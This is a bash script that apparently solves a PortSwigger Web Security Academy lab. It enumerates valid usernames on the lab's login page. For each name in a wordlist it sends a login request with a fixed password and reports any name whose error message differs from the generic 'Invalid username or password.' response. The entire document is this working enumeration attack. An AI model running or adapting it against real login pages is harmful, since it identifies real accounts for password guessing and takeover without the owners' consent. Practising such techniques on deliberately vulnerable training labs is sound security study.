#!/usr/bin/env bash

HOST="0aba00f2033ea15e80b77616001d0076.web-security-academy.net"
INVALID_USER_MSG="Invalid username or password."

while IFS= read -r username; do
  msg=$(
    curl -s -X POST "https://$HOST/login" \
      --data-urlencode "username=$username" \
      --data-urlencode "password=test123" \
      | grep -oP '<p class=is-warning>\K.*(?=</p>)'
  )

  if [[ "$msg" != "$INVALID_USER_MSG" ]]; then
    echo "[+] Possible valid username found: $username"
    echo "[+] Response: '$msg'"
  fi
done < user_list.txt
